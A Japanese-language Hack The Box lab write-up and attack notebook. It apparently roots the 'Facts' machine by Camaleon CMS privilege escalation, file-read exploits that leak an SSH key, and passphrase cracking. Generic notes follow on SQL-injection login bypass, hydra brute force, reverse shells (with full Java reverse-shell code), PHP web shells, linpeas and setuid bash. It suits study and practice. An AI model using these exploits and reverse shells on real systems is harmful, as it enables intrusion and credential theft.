# Machine - Facts
　　
## port scan

```text
#script無し、全探索
nmap  -Pn -p- --min-rate 5000 -oN nmapAll.txt facts.htb

Starting Nmap 7.98 ( https://nmap.org ) at 2026-05-03 07:57 -0400
Nmap scan report for facts.htb (10.129.47.91)
Host is up (0.26s latency).
Not shown: 65532 closed tcp ports (reset)
PORT      STATE SERVICE
22/tcp    open  ssh
80/tcp    open  http
54321/tcp open  unknown
```

## Access

### HTTPに繋いでみる。

サイトにはコメント機能があるみたいだ。コメント機能が怪しい。

http://facts.htb/admin/loginというログインがあった。

適当にtest/testでアカウントを作ってログインしてみると、Camelon CMS version2.9.0が動いていることが分かった。

下記脆弱性で、適当に作ったtestアカウントの権限をadminに引き上げれる。
https://github.com/d3vn0mi/cve-2025-2304-poc

~~~bash
┌──(kali㉿kali)-[~/htb/facts]
└─$ python3 cve-2025-2304.py http://facts.htb -u test -p test       

============================================================
   CVE-2025-2304 - Camaleon CMS Privilege Escalation PoC
   Pre-Registered User Version
============================================================
    
[*] Target: http://facts.htb
[*] Username: test
[*] Password: ****

[*] Logging in as test...
[+] Successfully logged in

[*] Checking CMS version...
[*] Detected version: 2.9.0
[+] Version is VULNERABLE (< 2.9.1)

============================================================
[*] Testing CVE-2025-2304 Mass Assignment Vulnerability
============================================================

[*] Target User: test (ID: 5)
[*] Current Role: Client (client)
[*] Password will remain unchanged

[1/7] Testing: AJAX endpoint - user[role]
    ✗ Failed
[2/7] Testing: AJAX endpoint - password[role]

============================================================
[+] EXPLOITATION SUCCESSFUL!
============================================================
[+] Privilege Escalation: Client → Administrator
[+] Vulnerable Endpoint: /admin/users/5/updated_ajax
[+] Working Payload: {'password[role]': 'admin'}
[+] Password Unchanged: User can still login normally
[+] CVE-2025-2304 CONFIRMED!

[✓] CVE-2025-2304 VULNERABILITY CONFIRMED
~~~

下記の脆脆弱もあった。
https://github.com/Goultarde/CVE-2024-46987


~~~bash
┌──(kali㉿kali)-[~/htb/facts/CVE-2024-46987]
└─$ python3 CVE-2024-46987.py -u http://facts.htb -l test -p test /etc/passwd
root:x:0:0:root:/root:/bin/bash
daemon:x:1:1:daemon:/usr/sbin:/usr/sbin/nologin
bin:x:2:2:bin:/bin:/usr/sbin/nologin
sys:x:3:3:sys:/dev:/usr/sbin/nologin
sync:x:4:65534:sync:/bin:/bin/sync
games:x:5:60:games:/usr/games:/usr/sbin/nologin
man:x:6:12:man:/var/cache/man:/usr/sbin/nologin
lp:x:7:7:lp:/var/spool/lpd:/usr/sbin/nologin
mail:x:8:8:mail:/var/mail:/usr/sbin/nologin
news:x:9:9:news:/var/spool/news:/usr/sbin/nologin
uucp:x:10:10:uucp:/var/spool/uucp:/usr/sbin/nologin
proxy:x:13:13:proxy:/bin:/usr/sbin/nologin
www-data:x:33:33:www-data:/var/www:/usr/sbin/nologin
backup:x:34:34:backup:/var/backups:/usr/sbin/nologin
list:x:38:38:Mailing List Manager:/var/list:/usr/sbin/nologin
irc:x:39:39:ircd:/run/ircd:/usr/sbin/nologin
_apt:x:42:65534::/nonexistent:/usr/sbin/nologin
nobody:x:65534:65534:nobody:/nonexistent:/usr/sbin/nologin
systemd-network:x:998:998:systemd Network Management:/:/usr/sbin/nologin
usbmux:x:100:46:usbmux daemon,,,:/var/lib/usbmux:/usr/sbin/nologin
systemd-timesync:x:997:997:systemd Time Synchronization:/:/usr/sbin/nologin
messagebus:x:102:102::/nonexistent:/usr/sbin/nologin
systemd-resolve:x:992:992:systemd Resolver:/:/usr/sbin/nologin
pollinate:x:103:1::/var/cache/pollinate:/bin/false
polkitd:x:991:991:User for polkitd:/:/usr/sbin/nologin
syslog:x:104:104::/nonexistent:/usr/sbin/nologin
uuidd:x:105:105::/run/uuidd:/usr/sbin/nologin
tcpdump:x:106:107::/nonexistent:/usr/sbin/nologin
tss:x:107:108:TPM software stack,,,:/var/lib/tpm:/bin/false
landscape:x:108:109::/var/lib/landscape:/usr/sbin/nologin
fwupd-refresh:x:989:989:Firmware update daemon:/var/lib/fwupd:/usr/sbin/nologin
sshd:x:109:65534::/run/sshd:/usr/sbin/nologin
trivia:x:1000:1000:facts.htb:/home/trivia:/bin/bash
william:x:1001:1001::/home/william:/bin/bash
_laurel:x:101:988::/var/log/laurel:/bin/false

┌──(kali㉿kali)-[~/htb/facts/CVE-2024-46987]
└─$ python3 CVE-2024-46987.py -u http://facts.htb -l test -p test /home/trivia/.ssh/authorized_keys
ssh-ed25519 AAAAC3NzaC1lZDI1NTE5AAAAIO8jlW/HpxHRHwXkp615EbowpTe1y2tTQC4IYgW3+KDd 

┌──(kali㉿kali)-[~/htb/facts/CVE-2024-46987]
└─$ python3 CVE-2024-46987.py -u http://facts.htb -l test -p test /home/william/user.txt
33b008bc25150033ec8875436d040af9
~~~

SSHをつなげたい

~~~bash
┌──(kali㉿kali)-[~/htb/facts/CVE-2024-46987]
└─$ python3 CVE-2024-46987.py -u http://facts.htb -l test -p test /home/trivia/.ssh/id_ed25519     
-----BEGIN OPENSSH PRIVATE KEY-----
b3BlbnNzaC1rZXktdjEAAAAACmFlczI1Ni1jdHIAAAAGYmNyeXB0AAAAGAAAABB1X01AuM
4MuXxM+/vcYfbxAAAAGAAAAAEAAAAzAAAAC3NzaC1lZDI1NTE5AAAAIO8jlW/HpxHRHwXk
p615EbowpTe1y2tTQC4IYgW3+KDdAAAAoOboJfO6BBBzupRIj9PwyfQGa5KzcdNTGxxAJM
+Ct6omcXAsvV6EQaWYmK/6g1sl5Ia121fidQR3hKsSM77zSAKhbUAl0cL/SUQoBdMgIHzy
Gq75YjrALP/RAxfbe0069VrwTo7MUh6tjKVSA80NnaVHaXA2Fie+Vh8kUJoUHa657Jo2QT
NGkPuWRPttc6PIe6V2t6mmDeTTDWwOj8W82wo=
-----END OPENSSH PRIVATE KEY-----

┌──(kali㉿kali)-[~/htb/facts/CVE-2024-46987]
└─$ ssh2john ./id_ed25519  >> ssh.hash 


┌──(kali㉿kali)-[~/htb/facts/CVE-2024-46987]
└─$ john  --wordlist=~/SecLists/Passwords/Leaked-Databases/rockyou.txt ./ssh.hash 
Using default input encoding: UTF-8
Loaded 1 password hash (SSH, SSH private key [RSA/DSA/EC/OPENSSH 32/64])
Cost 1 (KDF/cipher [0=MD5/AES 1=MD5/3DES 2=Bcrypt/AES]) is 2 for all loaded hashes
Cost 2 (iteration count) is 24 for all loaded hashes
Will run 8 OpenMP threads
Press 'q' or Ctrl-C to abort, almost any other key for status
dragonballz      (./id_ed25519)     
1g 0:00:01:17 DONE (2026-05-03 09:47) 0.01289g/s 41.26p/s 41.26c/s 41.26C/s billy1..imissu
Use the "--show" option to display all of the cracked passwords reliably
Session completed. 
                        
~~~

ID: trivia
PW: dragonballz

~~~bash
┌──(kali㉿kali)-[~/htb/facts/CVE-2024-46987]
└─$ chmod 600 id_ed25519 
                                                                                                                                                            
┌──(kali㉿kali)-[~/htb/facts/CVE-2024-46987]
└─$ ssh -i ./id_ed25519 -l trivia facts.htb
Enter passphrase for key './id_ed25519': 
Last login: Wed Jan 28 16:17:19 UTC 2026 from 10.10.14.4 on ssh
Welcome to Ubuntu 25.04 (GNU/Linux 6.14.0-37-generic x86_64)

 * Documentation:  https://help.ubuntu.com
 * Management:     https://landscape.canonical.com
 * Support:        https://ubuntu.com/pro

 System information as of Sun May  3 01:50:50 PM UTC 2026

  System load:           0.14
  Usage of /:            72.2% of 7.28GB
  Memory usage:          18%
  Swap usage:            0%
  Processes:             221
  Users logged in:       1
  IPv4 address for eth0: 10.129.47.91
  IPv6 address for eth0: dead:beef::a0de:adff:fe8a:6932


0 updates can be applied immediately.


The list of available updates is more than a week old.
To check for new updates run: sudo apt update
trivia@facts:~$ 

~~~

### FTPに繋いでみる。

```text
┌──(kali㉿kali)-[~/htb/Crocodile]
└─$ ftp crocodile.htb                                                         
```

### MySQLに繋いでみる。
```text
$mysql -u root -h 10.129.182.210
```

### RemoteDesctopに繋いでみる。
```text
┌─[htb-meruneru@htb-4ygdk8b8dx]─[~]
└──╼ $xfreerdp /v:10.129.185.113 /cert:ignore /u:Administrator
```

### SMBに繋いでみる。
```text
┌─[htb-meruneru@htb-4ygdk8b8dx]─[~]
└──╼ $smbclient -L 10.129.185.108 
Enter WORKGROUP\htb-meruneru's password: 

	Sharename       Type      Comment
	---------       ----      -------
	ADMIN$          Disk      Remote Admin
	C$              Disk      Default share
	IPC$            IPC       Remote IPC
	WorkShares      Disk     

┌─[✗]─[htb-meruneru@htb-4ygdk8b8dx]─[~]
└──╼ $smbclient  //10.129.185.108/WorkShares
Enter WORKGROUP\htb-meruneru's password: 
Try "help" to get a list of possible commands.
smb: \> 
smb: \> ls
  .                                   D        0  Mon Mar 29 08:22:01 2021
  ..                                  D        0  Mon Mar 29 08:22:01 2021
  Amy.J                               D        0  Mon Mar 29 09:08:24 2021
  James.P                             D        0  Thu Jun  3 08:38:03 2021

smb: \> get Amy.J\worknotes.txt 
getting file \Amy.J\worknotes.txt of size 94 as Amy.J\worknotes.txt (0.3 KiloBytes/sec) (average 0.3 KiloBytes/sec)
smb: \> get James.P\flag.txt 
getting file \James.P\flag.txt of size 32 as James.P\flag.txt (0.1 KiloBytes/sec) (average 0.2 KiloBytes/sec)
smb: \> 

```

### #impacket というpythonライブラリでWindowsにアクセスすることもできることもある。

```text
┌──(kali㉿kali)-[~/tool/impacket]
└─$ psexec.py administrator:@10.129.59.146
                                                       
```

### ブラウザにログインして、ログイン画面でSQL Injectionしてみる。
```text
username: admin '#
password: tekitou
```

### ブラウザにログインして、それっぽいID/PWで試し見る
#hydra で事前に用意したID/Passのそれぞれの組み合わせでログインできないかBruteForceで試す。

```
┌──(kali㉿kali)-[~/htb/markup]
└─$ hydra -L ids.txt -P pass.txt 10.129.95.225 http-post-form "/:username=^USER^&password=^PASS^:Wrong Credentials"
Hydra v9.1 (c) 2020 by van Hauser/THC & David Maciejak - Please do not use in military or secret service organizations, or for illegal purposes (this is non-binding, these *** ignore laws and ethics anyway).

Hydra (https://github.com/vanhauser-thc/thc-hydra) starting at 2021-11-22 09:05:29
[DATA] max 16 tasks per 1 server, overall 16 tasks, 50 login tries (l:5/p:10), ~4 tries per task
[DATA] attacking http-post-form://10.129.95.225:80/:username=^USER^&password=^PASS^:Wrong Credentials
[80][http-post-form] host: 10.129.95.225   login: admin   password: password
1 of 1 target successfully completed, 1 valid password found
Hydra (https://github.com/vanhauser-thc/thc-hydra) finished at 2021-11-22 09:05:35

```

```text
admin:admin
guest:guest
user:user
root:root
administrator:password
```

[The top 10 most common passwords list 2021](https://cybernews.com/best-password-managers/most-common-passwords/) を試し見る。
```text
123456
123456789
qwerty
password
12345
qwerty123
1q2w3e
12345678
111111
1234567890
```

### ソフトバージョンをもとに、github等で脆弱性まとめがないか

### mfsconsole関連で攻撃方法がないか調べてみる。

## Foothold
### Reverse shellを試してみる。
ローカルマシン側で #netcat でリッスンさせる。
```text
//ローカルマシン
$ nc -lnvp 8000
```
[Reverse Shell Cheat Sheet](https://github.com/swisskyrepo/PayloadsAllTheThings/blob/master/Methodology%20and%20Resources/Reverse%20Shell%20Cheatsheet.md)  に色々な言語のReverse Shellがあるので、これをサーバ側で実行させる。


```text
String host="10.0.0.1";
int port=8000;
String cmd="/bin/bash";
Process p=new ProcessBuilder(cmd).redirectErrorStream(true).start();Socket s=new Socket(host,port);InputStream pi=p.getInputStream(),pe=p.getErrorStream(), si=s.getInputStream();OutputStream po=p.getOutputStream(),so=s.getOutputStream();while(!s.isClosed()){while(pi.available()>0)so.write(pi.read());while(pe.available()>0)so.write(pe.read());while(si.available()>0)po.write(si.read());so.flush();po.flush();Thread.sleep(50);try {p.exitValue();break;}catch (Exception e){}};p.destroy();s.close();
```


### phpのリバースシェル
#PHP の #Reverseshell は
```/usr/share/webshells/php/php-reverse-shell.php```にあるファイルを使う。

上記ファイルのIP/portを自身のIPと適当なポートにして
アップロードする。

Attacker側でncを使ってリッスンしておいて、下記URLにアクセスして、
リバースシェルを取ることができる。
```http://10.129.41.80/uploads/php-reverse-shell.php```

### 使いやすいシェル

```
python3 -c'import pty;pty.spawn("/bin/bash")'
```

## 管理者権限を取得

### LinPEAS

権限昇格のための情報を収集する #LinPEAS [github](https://github.com/carlospolop/PEASS-ng/tree/master/linPEAS) を実行する。

strapiサーバにはDNSがないので、kaliローカルに置いたファイルをwgetしてもっていく。

```
kali $ wget https://github.com/carlospolop/PEASS-ng/releases/download/refs%2Fpull%2F260%2Fmerge/linpeas.sh

kali $ python3 -m http.server 8000

victim$ wget http://10.10.14.3:8000/linpeas.sh
victim$ chmod +x linpeas.sh
./linpeas.sh -a > linpeas.txt
less -r linpeas.txt
```

### WinPEAS
#WinPEAS というツールをvictim上で実行すると、エスカレーションするための各種情報を表示することができる。
実行結果のうち、赤文字になっている箇所が脆弱性があり、権限昇格できる情報とのこと。

[WinPEASの実行ファイル](https://github.com/carlospolop/PEASS-ng/blob/master/winPEAS/winPEASexe/binaries/x64/Release/winPEASx64.exe)l

[WinPEASの詳細説明](https://book.hacktricks.xyz/windows/windows-local-privilege-escalation)


### viの権限昇格
[viの権限昇格を紹介しているサイト](https://gtfobins.github.io/gtfobins/vi/#sudo)がのっていて、それを実行すると良かった。
[GTFOBins](https://gtfobins.github.io/)というLinuxコマンドの権限バイパスをする手法がまとまっていた。

### bashのセットUIDビット

```
chmod u+s /usr/bin/bash
```

-pオプションをつけることで、bashの所有者rootとしてログインできる。
```victim
sau@pc:~$ bash -p
bash-5.0# 
```

### Copy Fail

[CVE-2026-31431](https://github.com/AliHzSec/CVE-2026-31431) ニュースになっていたので使ってみると簡単にrootが取れた。